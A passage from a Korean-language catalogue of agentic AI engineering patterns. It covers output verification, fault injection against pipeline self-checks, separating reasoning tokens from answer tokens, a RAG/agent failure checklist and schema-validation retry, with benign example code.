- [VCR](https://github.com/vcr/vcr) — 원조 record/replay HTTP fixture 라이브러리예요.
- [Polly.JS](https://github.com/Netflix/pollyjs) — 같은 아이디어를 JavaScript에 적용했어요. request matching 규칙을 포함해요.
- [Docker Cagent](https://github.com/docker/cagent) — 결정적인 agent 테스트를 위한 proxy와 cassette 모델이에요.
- [OrcaReplay](https://github.com/Continuum-AI-Corp/OrcaReplay) — agent의 provider 경계에서 구현한 예예요. 위에서 설명한 divergence 판정을 포함해요. 이 패턴의 작성자가 관리해요. 단순 HTTP proxy 외에도 지금은 shell tool 호출용 PATH shim, 턴별 workspace 상태용 shadow git index, origin을 리다이렉트할 수 없는 agent용 opt-in `--tls-intercept` 모드로 기록해요.
- [Deterministic Replay for AI Agent Systems](https://arxiv.org/abs/2607.16200) (arXiv, 2026) — 외부 상호작용을 통해 agent 실행을 replay하는 방법을 다룬 독립적인 학술 연구예요.
- [culpa](https://github.com/AnshKanyadi/culpa) — agent 트래픽을 위한 독립적인 record/replay 구현이에요.

---

## Output Verification Loop

`output-verification-loop` · [View Original →](https://agentic-patterns.com/patterns/output-verification-loop/)

> LLM 출력에서 개별 claim을 추출해 각각 evidence 출처와 대조하고, 결과로 행동하기 전에 claim별 trust score를 반환해 검증함.

### Diagrams & Code

```javascript
output = agent.generate(prompt)
result = verify(output, context)

if result.trust_score >= threshold:
    proceed(output)
else:
    retry_with_feedback(result.flagged_claims)
```

### Problem

LLM agent는 사실 오류, 지어낸 인용, 근거 없는 claim을 자신 있게 출력한다. multi-agent pipeline에서는 한 agent의 hallucination이 다른 agent의 입력이 되어 문제가 커진다. 일반 reflection loop는 문체 문제는 잡지만 외부 evidence에 근거하지 않아 사실 오류가 그대로 통과한다.

### Solution

생성과 행동 사이에 검증 단계를 넣는다. 1) Claim extraction: LLM 출력을 개별 atomic claim으로 나눈다. 2) Evidence retrieval: claim마다 API, knowledge base, RAG store 같은 권위 있는 출처에서 지지하거나 반박하는 evidence를 가져온다. 3) Scoring: evidence 일치도로 claim별 trust score를 매기고 전체 출력의 종합 신뢰도를 반환한다. agent나 orchestrator는 점수로 진행, 수정 prompt로 재시도, 사람에게 escalation 중 하나를 정한다. multi-agent 시스템에서는 agent 간 hand-off마다 검증해 오류 전파를 막고, 서명·timestamp가 있는 verification receipt로 audit trail을 남긴다.

### When to use

- agent 출력이 의사결정이나 하위 agent로 이어질 때
- hallucination 위험이 무시할 수 없을 때
- compliance상 audit trail이 필요할 때

### Avoid when

- 사실 claim이 없는 순수 창작 출력
- latency 예산이 500ms 미만일 때

### Trade-offs: Pros

- reflection loop가 놓치는 사실 오류를 잡음
- 단순 pass/fail 대신 정량화된 신뢰도를 제공함
- receipt로 audit trail을 남김
- multi-agent pipeline 전반에 조합 가능함

### Trade-offs: Cons

- 검증 호출마다 latency가 추가됨
- evidence 품질이 검증 품질의 한계가 됨
- 도메인에 맞는 evidence 출처가 필요함

### How to use it

- 다른 단계가 의존할 사실 주장을 만드는 에이전트 단계 뒤에는 검증 호출을 넣어요.
- 도메인에 맞는 trust-score 임계값을 정해요(의료/금융은 높게, 탐색적 리서치는 낮게).
- swarm이나 multi-agent 파이프라인에서는 최종 출력만 검증하지 말고, 모든 에이전트 경계에서 검증해요.
- 규정 준수 감사 기록이 필요하면, 검증 영수증(verification receipt)을 저장해요.

Known implementations

- [VeroQ Shield](https://github.com/veroq-ai/shield) -- 증거 체인을 갖춘 주장 단위 검증, Python과 TypeScript SDK를 제공해요. air-gapped 배포를 위한 self-hosted Docker 옵션이 있어요. 초기 단계의 벤더 프로젝트예요(커밋 몇 개, 릴리스 없음, 월 $24에서 $399까지의 유료 SaaS 요금제). 패턴 작성자와 veroq-ai 사이의 관계는 공개되지 않았어요.
- [OpenFactCheck](https://arxiv.org/abs/2405.05583) -- 같은 주장 분해와 증거 검색 파이프라인을 제공하는 오픈소스 라이브러리예요.

### References

- [VeroQ Shield -- LLM output verification](https://github.com/veroq-ai/shield)
- [FActScore: Fine-grained Atomic Evaluation of Factual Precision in Long Form Text Generation](https://aclanthology.org/2023.emnlp-main.741/) (Min et al., EMNLP 2023) -- 이 패턴이 따르는 계보를 세웠어요. 이 계보는 출력을 원자 단위 주장으로 나누고 근거로 확인해요.
- [OpenFactCheck: Building, Benchmarking Customized Fact-Checking Systems and Evaluating the Factuality of Claims and LLMs](https://arxiv.org/abs/2405.05583) (2024) -- 이 파이프라인의 오픈 소스 구현이고, 지금도 관리돼요.
- [Self-Refine: Iterative Refinement with Self-Feedback](https://arxiv.org/abs/2303.17651) (Madaan et al., 2023) -- 관련 연구예요. 하지만 외부 근거에 기반한 확인이 없어요.
- [FacTool: Factuality Detection in Generative AI](https://arxiv.org/abs/2307.13528) -- 주장 단위 검증에 대한 학술적 접근이에요.

---

## Own-Check Fault Injection

`own-check-fault-injection` · [View Original →](https://agentic-patterns.com/patterns/own-check-fault-injection/)

> 실행 중인 agent pipeline 안에 통제된 fault를 심고, pipeline 자체 check가 detection act를 내는지 채점함. detected, reacted, recovered를 별도 판정으로 유지함.

### Problem

Multi-agent pipeline은 reviewer agent, guardrail callback, escalation interrupt, orchestrator progress ledger 같은 자체 품질 장치 뒤에 실제 작업을 두는 경우가 많음. 그 바탕에는 "pipeline 중간에 문제가 생기면 어떤 check가 잡아낼 것"이라는 가정이 있지만, 이 가정은 거의 검증되지 않음. End-to-end pass rate는 좋은 답이 나왔는지만 알려 줄 뿐, 잘못된 입력을 무언가가 알아챘는지는 알려 주지 않음. 손상된 tool result를 조용히 흡수하고도 정답을 내면 dashboard는 녹색이고, capability benchmark와 외부 monitor도 이미 비용을 들인 self-verification이 실제로 작동하는지는 묻지 않음.

### Solution

실행마다 통제된 fault 하나를 live 실행에 주입하고 pipeline에는 알리지 않은 채, pipeline 자체 구성 요소가 한 행동만 채점함. Detection 경로에 외부 monitor를 두지 않음. 첫째, detected(reviewer reject, guardrail block, escalation, 이유가 있는 retry 같은 detection act), reacted(이후의 교정 행동), recovered(최종 출력이 no-fault baseline과 같은 기준 통과)를 독립 축으로 채점하고 섞지 않음. 핵심 지표는 recovered는 true이고 detected는 false인 recovery without detection, 즉 조용한 흡수임. 둘째, framework 문서 기반으로 detection act에 해당하는 surface 목록을 데이터 수집 전에 공개하고 결정적으로 판정하며, LLM judge는 별도 tier로 분리함. 셋째, fault 없이 baseline이 통과한 cell만 채점하고, baseline 실패나 fault 주입 미확인 cell은 miss로 세지 않고 제외 후 항목별 기록함. 대표 operator는 Tool-result corruption, False success, Message alteration, Model downgrade, Stale context, Silent no-op임.

### When to use

- reviewer agent, critic stage, guardrail callback을 배포하고 이를 신뢰성 근거로 삼는 경우
- "end-to-end pass rate가 높다"보다 강한 보증 근거가 필요한 경우
- 되돌리기 비싼 side effect를 agent에게 맡기려는 경우

### Avoid when

- 측정할 내부 검증 단계가 없는 single-turn prompt pipeline
- 주입된 실패에서의 신뢰성이 아닌 capability benchmarking만 필요한 경우

### Trade-offs: Pros

- end-to-end 정확도만으로는 보이지 않는 조용한 흡수(recovery without detection)를 드러냄
- 사전 공개 mapping과 결정적 판정으로 결과 조작 의심을 막음
- baseline 검증과 제외 규칙으로 가짜 miss를 방지함

### Trade-offs: Cons

- 비용과 blast radius: 모든 cell이 실제 model 실행이므로 circuit breaker가 필요하고, live side effect가 있는 pipeline에는 주입 금지
- 측정 도구가 시스템을 교란함: output contract 변경으로 clean-run stall rate가 3/25에서 18/25 seed로 상승한 사례가 있어 no-fault baseline 재실행과 비교 공개가 필요함
- 텍스트 매칭 판정의 false-positive 하한: clean run에서의 substring 출현 base rate를 함께 측정해야 함
- 일부 operator는 일부 surface에서 signal이 없음(예: silent model downgrade는 텍스트 report로 감지 불가), 이는 낮은 점수가 아닌 no signal로 보고함
- Pipeline 형태가 cross-framework 비교를 교란함: 마지막 check 이후 들어간 fault는 structural zero이므로 모든 구성이 구조적으로 감지 가능한 operator만 비교함
- 결과는 version과 model에 묶임: version을 고정·명시하고 일반화를 자제함

### Evidence

세 가지 프로덕션 프레임워크(LangGraph, CrewAI, AutoGen/Magentic-One)에 900개가 넘는 결함을 주입했어요. 자체 검사의 탐지율 중앙값은 **16.7%**였어요. **모든** 구성에서 가장 흔한 결과는 탐지 없는 복구였고, 유효한 결함의 51–61%를 차지했어요. 문서화가 가장 잘된 가드레일 구성도 기본 구성보다 크게 낫지 않았어요. 같은 825개 짝 셀에 이상 우선 보고 요구를 더하자, 중앙값이 **55.0%**로 올랐어요. 반면 수정 행동은 그대로였어요. 원래 탐지 표면에서는 탐지 없는 복구가 여전히 50% 근처였어요. 이 패턴의 핵심 주장은 이 구분이에요. 조용한 흡수가 *읽을 수 있게* 되었지만, 수정되지는 않았어요.

### How to use it

1. **기계적인 통과 기준이 있는 작업 하나를 골라요.** 사람이 성공을 판단해야 하면, 기준선(baseline)을 세울 수 없어요. 그러면 그 뒤의 모든 것이 의견이 돼요.
2. **아무것도 실행하기 전에, 내 스택의 detection-act 매핑을 기록해요.** 내 프레임워크에서 어떤 이벤트가 "검사가 작동했다"를 뜻하나요? 그것을 적어 두세요. 문서에 있는 surface가 실제로 없으면, 조용히 넘기지 말고 공개적으로 지우세요.
3. **기준선을 먼저 만들어요.** 작업을 결함 없이 여러 seed로 실행해요. 통과한 cell만 남겨요.
4. **실행 한 번에 결함 하나만 주입해요.** 정해진 seam에 주입하고, 결함이 실제로 들어갔는지 확인해요.
5. **세 축을 따로 점수 매겨요.** 그리고 recovery-without-detection 비율을 공개해요. 보통 이 숫자가 사람들의 생각을 바꿔요.
6. **detection이 낮으면, 능력의 부족이라고 가정하기 전에 프로토콜의 부족인지 테스트해요.** 비용이 적은 probe가 있어요. 각 reviewer가 verdict를 내기 *전에*, 알아챈 모든 불일치를 보고하게 해요. 충돌하는 값은 정확히 인용하게 해요. detection이 크게 오르면, 모델은 이미 알아채고 있었어요. 프로토콜이 알아챈 것을 보낼 곳을 주지 않았을 뿐이에요.
7. **그 수정이 무엇을 주고 무엇을 주지 않는지 지켜봐요.** 보고는 반응이 아니에요. reviewer는 모순을 말하고도 승인할 수 있어요. 측정해 보면, 교정 행동은 보고와 함께 전혀 오르지 않는 경우가 많아요. "이제 pipeline이 알려 준다"는 실제 성과지만, 부분적인 성과로 보세요.

worker 지시를 다시 쓰는 orchestrator 방식의 pipeline에서는, 프로토콜 요구 사항이 **output format contract**의 일부일 때만 살아남아요. 부가 지시는 다시 쓰이면서 사라져요. format 요구 사항은 사라지지 않아요.

### References

- [MAS-FIRE: Fault Injection and Reliability Evaluation for LLM-Based Multi-Agent Systems](https://arxiv.org/abs/2602.19843) — Jia et al. 학술 멀티 에이전트 시스템에서 자체 메커니즘의 결함 탐지율을 정립해요.
- [AgentAssay](https://arxiv.org/abs/2603.02601) — Bhardwaj. 외부 판정 아래에서 모델 교체와 버전 다운그레이드 연산자로 에이전트 mutation score를 정식화해요.
- [On the Resilience of LLM-Based Multi-Agent Collaboration with Faulty Agents](https://arxiv.org/abs/2408.00989) — AutoInject. 에이전트 메시지에 실수를 주입해요. 최종 작업 복구를 보고해요. 이 값은 이 패턴이 탐지와 따로 다루는 바로 그 값이에요.
- [Failing Tools: Benchmarking LLM Agent Recovery Under Runtime Tool Failures](https://openreview.net/forum?id=j7YsSnA64D) — 도구 실패 상황에서 단일 에이전트의 탐지와 복구를 다뤄요.
- [Assessing and Enhancing the Robustness of LLM-based Multi-Agent Systems Through Chaos Engineering](https://arxiv.org/abs/2505.03096) — Owotogbe. 에이전트 시스템을 카오스 엔지니어링 관점으로 다뤄요.
- 알려진 구현: [Sabot](https://github.com/Jott2121/sabot) — 이 패턴을 세 가지 프로덕션 프레임워크에 적용하는 공개 명세이자 Apache-2.0 하네스예요. 탐지-행동 매핑, 시드, 앵커를 점수 실행 전에 미리 등록해요. 오프라인 재계산을 위해 전체 원시 트레이스 코퍼스를 공개해요. 이 패턴의 기여자가 만들었어요. 위에서 설명한 매핑 우선 방식과 퍼널 분리 방식의 실제 예로 실어요.

---

## Reasoning-Token Firewall

`reasoning-token-firewall` · [View Original →](https://agentic-patterns.com/patterns/reasoning-token-firewall/)

> agent 결과를 answer 타입 stream event로만 조립함. 섞여 나오는 reasoning token을 문자열 제거 방식으로 걸러내지 않음.

### Diagrams & Code

```javascript
result = ""
for event in stream:
    if event.type == ANSWER:      # e.g. "text" / content / text-block
        result += event.data
    # reasoning events ("thought" / reasoning_content) are never read here
emit(result)
```

```mermaid
graph LR
  S[Model stream] -->|type = answer| R[Result buffer]
  S -.type = reasoning.-> X[Dropped: never read]
  R --> A[Artifact: file / memory / notify / next agent]
```

### Problem

reasoning model은 한 응답에서 비공개 chain-of-thought와 최종 답변이라는 두 종류의 token을 냄. harness가 전체 stream으로 결과를 만든 뒤 문자열 heuristic으로 reasoning을 지우려 하면 결국 누출이 생김. reasoning에는 안정된 구분자가 없고 model과 version마다 형태가 다르며, 한 번만 놓쳐도 원본 chain-of-thought가 파일, memory store, 알림, 다음 agent의 context에 들어감. 이 누출은 겉모양 문제에 그치지 않음. chain-of-thought에는 덜 된 결론, 버린 계획, 민감한 작업 데이터가 자주 들어 있고, 영구 산출물에 들어가면 의도한 답과 구분할 수 없으며 memory와 context를 부풀리고 공개 의도가 없던 내용을 드러낼 수 있음.

### Solution

응답을 typed event로 보고, 지우지 않고 골라냄. provider는 이미 reasoning chunk와 answer chunk를 구분해 label을 붙임(type: "thought" vs type: "text", reasoning_content vs content, thinking block vs text block). 결과는 answer 타입 event만 이어 붙여 조립하고, reasoning 타입 event는 결과 경로에서 아예 읽지 않음. 따라서 firewall은 섞인 텍스트에 대한 사후 filter가 아니라 조립 시점의 구조적 장치임. 선택 방식은 reasoning marker의 blacklist가 아니라 answer 타입 event의 whitelist임(blacklist는 처음 보는 marker에서 열린 채 실패하고, whitelist는 닫힌 채 실패함). 산출물을 조립하는 단일 choke point에서 적용해 파일 쓰기, memory, 알림, 다음 agent 등 모든 하위 소비자가 보장을 그대로 물려받게 하고, harness마다 다른 채널 label을 adapter 안에서 하나의 내부 "answer vs reasoning" 구분으로 정규화함.

### When to use

- harness가 한 응답 안에서 reasoning token과 answer token을 함께 stream하는 경우
- agent 출력을 commit하거나, memory에 저장하거나, 사용자나 다른 agent에 전달하는 경우

### Avoid when

- model이 별도 reasoning 채널 없이 stream하지 않는 단일 답변을 돌려주는 경우
- provider가 reasoning chunk와 answer chunk에 label을 안정적으로 붙이지 않는 경우

### Trade-offs: Pros

- 누출을 하나씩 고치지 않고 chain-of-thought 누출 버그 전체 부류를 없앰
- 깨지기 쉬운 reasoning 구분자 대신 provider의 event 타입에 의존하므로 model과 version 변경에 강함
- 적용 지점이 하나이고, memory와 산출물을 깨끗하고 작게 유지함

### Trade-offs: Cons

- provider가 채널 label을 정확히 붙여야 함. label이 잘못된 chunk 하나로 무력화됨
- reasoning이 실제로 필요하면(debugging, 투명성) 별도 opt-in 채널이 필요함. verbose-reasoning-transparency 참고
- stream하지 않거나 타입이 없는 응답은 구조적 선택을 쓸 수 없어 더 약한 heuristic으로 돌아감

### How to use it

- 하네스가 추론을 별도 스트림 채널로 내보낼 때(OpenAI reasoning 모델, Anthropic extended-thinking 블록, DeepSeek `reasoning_content`, xAI thought 청크), **그리고** 답변을 저장하거나 전달할 때 이 패턴을 써요.
- 전제 조건: 이벤트에 타입을 붙이는 스트리밍 모드나 JSON 모드, 그리고 하네스마다 조립 함수 하나가 필요해요.
- 각 하네스를 내부 envelope로 정규화하는 어댑터에 firewall을 두세요. 그러면 하위 스킬이 실수로라도 누출을 다시 만들 수 없어요.
- 회귀 테스트를 추가하세요. 이 테스트는 추론 청크가 든 스트림을 넣고, 출력 결과에 그 텍스트가 하나도 없는지 확인해요.

### Evidence

- **근거 등급:** medium
- **가장 가치 있는 발견:**
  - 공개된 멀티 하네스 어댑터(`aeonfun/aeon`)에서, xAI 경로는 `type=="text"` 청크만으로 `.result`를 만들고 `type=="thought"`는 읽지 않아요. Mistral-Vibe 경로는 어시스턴트의 `content`를 쓰고 `reasoning_content`는 쓰지 않아요. Codex 경로는 reasoning이 아니라 마지막 `agent_message`를 써요. 하나의 방화벽 계약이 9개의 코딩 에이전트 하네스에 적용돼요. 이 저장소는 그중 6개를 실제 CLI에서 왕복 테스트했다고 기록해요.
  - 그 프로젝트의 실행 기록을 보면, 전체 스트림으로 결과를 만들 때 정확히 chain-of-thought가 새었어요. 구조적으로 답변만 고르는 방식으로 바꾸자, 누출을 하나씩 막는 대신 유형 전체로 없앴어요.
- **검증 안 됨 / 불확실:** 다른 프레임워크에서 이 누출이 얼마나 흔한지 몰라요. 또 모든 제공자가 모든 모드(스트리밍과 비스트리밍, 도구 호출, 거절)에서 깨끗한 type 레이블을 보장하는지 몰라요.

### References

- Aeon harness-adapter, 9개 harness에서 firewall을 구현한 예: [https://github.com/aeonfun/aeon/tree/main/harness-adapter](https://github.com/aeonfun/aeon/tree/main/harness-adapter)
- DeepSeek reasoning model API, `reasoning_content`를 `content`와 따로 반환해요: [https://api-docs.deepseek.com/guides/reasoning_model](https://api-docs.deepseek.com/guides/reasoning_model)
- Anthropic extended thinking, thinking block은 text block과 다른 block 유형이에요: [https://platform.claude.com/docs/en/build-with-claude/extended-thinking](https://platform.claude.com/docs/en/build-with-claude/extended-thinking)
- 관련되고 보완하는 패턴: `chain-of-thought-monitoring-interruption` (실행 중에 안전을 위해 CoT를 지켜봐요. 의도는 다르고, 채널은 같아요).

---

## Reliability Problem Map Checklist for RAG and Agents

`wfgy-reliability-problem-map` · [View Original →](https://agentic-patterns.com/patterns/wfgy-reliability-problem-map/)

> RAG 또는 agent 장애마다 고정된 16개 질문의 실패 체크리스트를 실행하고, 결과를 수리 조치에 연결한 뒤, 같은 실패 사례를 다시 테스트함

### Problem

RAG pipeline과 agent 시스템은 진단이 어려운 방식으로 자주 실패함: 누락된 context, 불안정한 검색, 깨지기 쉬운 tool 계약, 데이터 업데이트 후의 불안정한 동작. 팀은 이런 실패를 먼저 prompt 반복 수정이나 모델 설정 조정으로 다루는 경우가 많아, 장애가 무작위로 느껴지고 고치는 비용이 큼. 이 패턴은 모호한 실패를 실행 가능한 수리 경로로 바꾸는 공유되고 반복 가능한 분류 절차의 필요를 다룸.

### Solution

모든 장애 대응의 첫 단계로 고정된 신뢰성 체크리스트(Problem Map)를 사용함. 체크리스트는 반복되는 실패 유형을 4개 영역으로 묶음: 검색 동작, vector / index 동작, prompt와 tool 계약, 배포와 운영 상태. 팀은 실패 사례마다 체크리스트 항목에 답해 장애를 분류함. 확인된 실패는 소수의 수리 조치에 연결하고, 같은 재현 사례로 다시 테스트함. 이를 통해 장애에 대한 일관된 용어가 생기고, 대응이 즉흥적이지 않고 구조적으로 유지됨.

### When to use

- RAG 또는 agent 장애의 진단이 어려울 때
- 팀이 prompt를 무작위로 바꿔 장애를 고칠 때
- 팀에 실패 유형을 위한 공통 용어가 필요할 때

### Avoid when

- 자동화된 eval과 metric이 이미 근본 원인을 찾을 때
- 팀이 전체 분류 순서를 먼저 실행하지 않을 때

### Trade-offs: Pros

- 팀에 흔한 agent/RAG 실패를 위한 공통 언어 제공
- LLM provider, orchestration stack, vector store에 관계없이 동작
- 무작정 prompt 변경 대신 목표가 분명한 수정 유도
- 반복 가능한 장애 이력 생성

### Trade-offs: Cons

- 전체 분류 순서를 먼저 실행하는 규율 필요
- 자동화된 eval이나 metric을 대체하지 못함
- 수리 조치는 여전히 기술 stack마다 유지 관리 필요

### Example

벡터 유사도 점수가 높은데도 답변이 잘못된 스니펫을 인용하는 RAG 시스템을 생각해 봐요. 기존 디버깅 방식에서는 retriever 가중치를 조정하거나 프롬프트를 고쳐요.

**WFGY Problem Map 사용:**

1. 체크리스트를 따라가서 Problem #1 (Hallucination & Chunk Drift)과 Problem #5 (Semantic != Embedding)를 찾아요.
2. Problem #1에는 Delta S meter를 적용해서 의미 긴장도를 측정해요(>0.6이면 실패를 뜻해요). lambda_observe로 발산하는 논리 흐름을 표시해요.
3. Problem #5에는 BBMC residue minimization을 적용해서 의미 잔차를 계산해요. 긴장도가 높은 청크는 거부해요.
4. 같은 쿼리를 다시 실행하고 프로젝트 자체 목표값(Delta S <= 0.45, coverage >= 0.70)과 비교해요.

**결과:** 프로젝트 자체 설명에 따르면, 시스템은 이제 생성 전에 오해를 부르는 청크를 명시적으로 거부해요. 출력 후에 고치는 대신 "semantic firewall"을 만들어요.

### Technical Details

The 16 Problem Map Modes

| # | 문제 영역 | 무엇이 깨지나 |
|---|---|---|
| 1 | **[IN]** hallucination & chunk drift | 검색이 틀리거나 관련 없는 내용을 반환해요 |
| 2 | **[RE]** interpretation collapse | 청크는 맞지만 논리가 틀려요 |
| 3 | **[RE]** long reasoning chains | 여러 단계 작업에서 점점 벗어나요 |
| 4 | **[RE]** bluffing / overconfidence | 자신 있지만 근거 없는 답변 |
| 5 | **[IN]** semantic != embedding | cosine 일치 != 실제 의미 |
| 6 | **[RE]** logic collapse & recovery | 막다른 길에 빠져서 통제된 리셋이 필요해요 |
| 7 | **[ST]** memory breaks across sessions | 맥락을 잃고 연속성이 없어요 |
| 8 | **[IN]** debugging is a black box | 실패 경로를 볼 수 없어요 |
| 9 | **[ST]** entropy collapse | attention이 무너지고 출력이 일관되지 않아요 |
| 10 | **[RE]** creative freeze | 밋밋하고 글자 그대로인 출력 |
| 11 | **[RE]** symbolic collapse | 추상적/논리적 프롬프트가 깨져요 |
| 12 | **[RE]** philosophical recursion | 자기 참조 루프, 역설 함정 |
| 13 | **[ST]** multi-agent chaos | 에이전트가 서로의 논리를 덮어쓰거나 어긋나요 |
| 14 | **[OP]** bootstrap ordering | 의존성이 준비되기 전에 서비스가 실행돼요 |
| 15 | **[OP]** deployment deadlock | 인프라에서 순환 대기가 생겨요 |
| 16 | **[OP]** pre-deploy collapse | 첫 호출에서 버전 불일치 / secret 누락 |

**Layer Codes:** [IN] Input & Retrieval, [RE] Reasoning & Planning, [ST] State & Context, [OP] Infra & Deployment

Core WFGY Instruments

이 도구들은 개인 프로젝트 하나가 정의한 프로젝트 내부 개념이에요. 독립적인 검증은 없어요. 아래 숫자 임계값은 프로젝트가 스스로 보고한 값이에요. README도 이 값이 내부용이고 설정에 따라 다르다고 단서를 달아요. 검증된 측정 도구가 아니라 한 팀의 용어로 보세요.

- **Delta S (ΔS):** 의미 긴장도를 측정해요(자체 보고 임계값: ≤0.45 양호, >0.60 실패)
- **lambda_observe:** 논리 방향성을 모니터링해요(수렴, 발산, 혼돈)
- **epsilon_resonance:** 도메인 수준의 조화를 조정해요
- **BBMC:** 의미 잔차를 최소화해요
- **BBCR:** 논리 복구를 위해 롤백하고 브랜치를 생성해요
- **BBPF:** 발산하는 브랜치를 유지해요
- **BBAM:** 노이즈 토큰을 억제해요
- **Semantic Tree:** Delta S 태그가 붙은 노드로 구성된 계층형 메모리 구조

Key Insight

WFGY는 출력 후에 고치는 대신 생성 **전에** 의미 안정성을 검증하는 "semantic firewall"을 구현해요. 실패 모드를 명확히 매핑하고 모니터링하면, 그 설정에서는 대체로 고친 상태가 유지돼요. 이 체크리스트 기반 분류 방식은 종류 면에서 새롭지 않아요. RAG/에이전트 전용 실패 분류에 관한 학계와 업계의 선행 연구가 직접 있어요. 가장 대표적인 것은 Barnett et al.의 "Seven Failure Points When Engineering a Retrieval Augmented Generation System" (arXiv:2401.05856)이에요. WFGY의 4개 영역, 16개 모드 분류와 도구들은 그 선행 연구 위에 더한 개인 프로젝트의 기여예요. 최초는 아니에요.

### How to use it

1. 실패한 trace, query, 또는 대화 하나를 수집해요.
2. 그 사례에 대해 16개 질문으로 된 Problem Map을 하나씩 확인해요.
3. 활성화된 실패 모드를 표시해요.
4. 그 모드에 연결된 수리 조치를 실행해요(예: chunking 조정, embeddings/indexes 재구축, prompt/tool 계약 수정, ingestion 순서 수리).
5. 같은 실패 사례를 다시 실행하고, 이제 해결된 확인 항목을 기록해요.

시간이 지나면 이것은 팀을 위한 가벼운 사고 기억 저장소가 돼요.

### References

- [WFGY Problem Map README](https://github.com/onestardao/WFGY/blob/main/ProblemMap/README.md)
- [WFGY Problem Map Repository](https://github.com/onestardao/WFGY/tree/main/ProblemMap)
- [Semantic Clinic Index](https://github.com/onestardao/WFGY/blob/main/ProblemMap/SemanticClinicIndex.md)
- [Grandma's Clinic (Beginner-Friendly)](https://github.com/onestardao/WFGY/blob/main/ProblemMap/GrandmaClinic/README.md)
- Barnett et al., "Seven Failure Points When Engineering a Retrieval Augmented Generation System" ([arXiv:2401.05856](https://arxiv.org/abs/2401.05856), 2024): RAG 실패 분류에 관한 선행 학술 연구
- "Agentic Retrieval-Augmented Generation: A Survey" (arXiv:2501.09136, 2025)

---

## Schema Validation Retry with Cross-Step Learning

`schema-validation-retry-cross-step-learning` · [View Original →](https://agentic-patterns.com/patterns/schema-validation-retry-cross-step-learning/)

> 실패한 structured output을 validation 오류를 피드백으로 넣어 재시도하고, 이전 step의 최근 오류를 이후 프롬프트에 추가해 같은 실수의 반복을 막는 패턴

### Diagrams & Code

```typescript
async function invokeWithRetry<T>(
  ctx: AgentContext,
  schema: z.ZodType<T>,
  msgs: Message[],
  stepIndex: number,
): Promise<T> {
  const maxAttempts = 3;

  for (let attempt = 0; attempt < maxAttempts; attempt++) {
    const result = await ctx.llm.invokeStructured({ schema }, msgs);

    if (result.parsed) {
      // Success: clear this step's errors so they do not steer later steps
      ctx.schemaErrors = ctx.schemaErrors.filter((e) => e.stepIndex !== stepIndex);
      return result.parsed;
    }

    const error = getZodError(result.rawText);

    // Store for cross-step learning
    ctx.schemaErrors.push({ stepIndex, error, rawResponse: result.rawText || "", timestamp: Date.now() });

    // Append error feedback for the retry
    msgs = [
      ...msgs,
      { role: "assistant", content: result.rawText },
      { role: "user", content: `Validation errors:\n${error}\nPlease fix.` },
    ];
  }

  throw new SchemaValidationError(`Failed after ${maxAttempts} attempts`, {
    stepIndex,
    errors: ctx.schemaErrors.slice(-3),   // Last 3 errors
  });
}

function getZodError(rawText: string): string {
  try {
    const result = zodSchema.safeParse(JSON.parse(rawText));   // One "path: message" line per issue
    return result.success ? "" : result.error.issues.map((issue) => `${issue.path.join('.')}: ${issue.message}`).join('\n');
  } catch {
    return "Failed to parse as JSON";
  }
}
```

```typescript
// Before each step, append recent errors to guide the LLM
const recentErrors = ctx.schemaErrors
  .slice(-3)                               // Only the last 3, to avoid context bloat
  .filter((e) => e.stepIndex < stepIndex)  // Only from previous steps
  .map((e) => `Step ${e.stepIndex}: ${e.error}`)
  .join('\n');

if (recentErrors) {
  msgs.push({ role: "system", content: `Recent schema validation errors to avoid:\n${recentErrors}` });
}
```

```mermaid
sequenceDiagram
    participant LLM as LLM
    participant V as Zod Validator
    participant Ctx as Agent Context

    loop Multi-step workflow
        LLM->>Ctx: Prepare messages with the last 3 errors from earlier steps
        LLM->>V: Structured output
        alt Valid
            V-->>LLM: Success (clear this step's errors)
        else Invalid (up to 3 attempts)
            V-->>LLM: Zod error details
            LLM->>Ctx: Store the error
            LLM->>LLM: Retry with the error as feedback
        end
    end
```

```typescript
const ActionSchema = z.object({
  type: z.enum(['click', 'fill', 'wait', 'scroll']),
  elementId: z.string().min(1, "elementId is required"),
  arguments: z.array(z.string()).optional(),
  confidence: z.number().min(0).max(1),
});

const StepOutputSchema = z.object({
  action: ActionSchema,
  reasoning: z.string().max(500, "Keep reasoning concise"),
});
```

```typescript
const context: AgentContext = {
  schemaErrors: [],
  config: {
    maxValidationAttempts: 3,   // Retry attempts per step
    errorHistorySize: 10,       // How many errors to keep
    crossStepErrorCount: 3,     // How many to inject per step
  },
};
```

### Problem

LLM은 기대 schema에 맞는 유효한 structured output을 항상 만들지는 못함. 단일 시도 validation은 고칠 수 있는 실수를 task 실패로 만들고, multi-step workflow에서 문제가 누적됨. 주요 문제는 Zod나 JSON Schema에 맞지 않는 JSON 생성, 한 번의 실패로 workflow 전체 종료, step마다 같은 오류의 독립적 반복, 실패 응답의 context와 비용 소모.

### Solution

실패한 structured output을 validation 오류를 피드백으로 넣어 재시도하고, 이전 step의 최근 오류를 이후 프롬프트에 추가함. agent가 workflow 전체에서 validation 실패로부터 학습함. OpenAI Structured Outputs와 Anthropic structured outputs(2025-11-13 beta 후 정식 제공)는 decoding을 제한해 문법적 schema 위반을 막음. 이 client-side 패턴은 provider에 강제 기능이 없을 때, JSON Schema로 표현할 수 없는 제약(예: 필드 간 비즈니스 규칙)을 검증할 때, cross-step 오류 학습이 유용한 multi-step workflow에서 사용. 업계 관행은 2-3회 재시도이며, 성공 시 해당 step 오류를 지우고 이전 step의 최근 3개 오류만 rolling window로 system 메시지에 포함함.

### When to use

- multi-step workflow가 schema에 맞는 LLM 출력에 의존하는 경우
- 한 번의 schema 위반이 workflow 전체를 끝내는 경우
- 같은 validation 오류가 여러 step에서 반복되는 경우

### Avoid when

- API가 structured outputs 또는 tool use로 schema를 server-side에서 강제하는 경우
- 추가 LLM 호출의 latency나 비용을 감당할 수 없는 경우

### Trade-offs: Pros

- 높은 성공률: 3회 재시도로 structured output 신뢰성이 크게 향상
- Cross-step 학습: workflow 전체에서 같은 실수 반복 방지
- 상세한 오류 피드백: Zod 오류가 LLM의 구체적 수정을 안내
- 디버깅 개선: 오류 기록이 진단 기록이 됨
- 조절 가능한 균형: 비용과 latency에 맞춰 시도 횟수 조정

### Trade-offs: Cons

- latency, 비용, context 증가: 재시도마다 LLM 호출 추가, 실패 시도도 token 소모, 무제한 오류 기록은 context 비대화
- 보장 없음: 일부 LLM은 오류로부터 수정에 어려움
- 복잡성: 유지할 재시도 로직과 오류 상태 증가

### How to use it

1. 엄격한 스키마를 정의해요

오류 메시지가 분명한 엄격한 스키마를 써요:

(코드는 위 Diagrams & Code에 있어요)

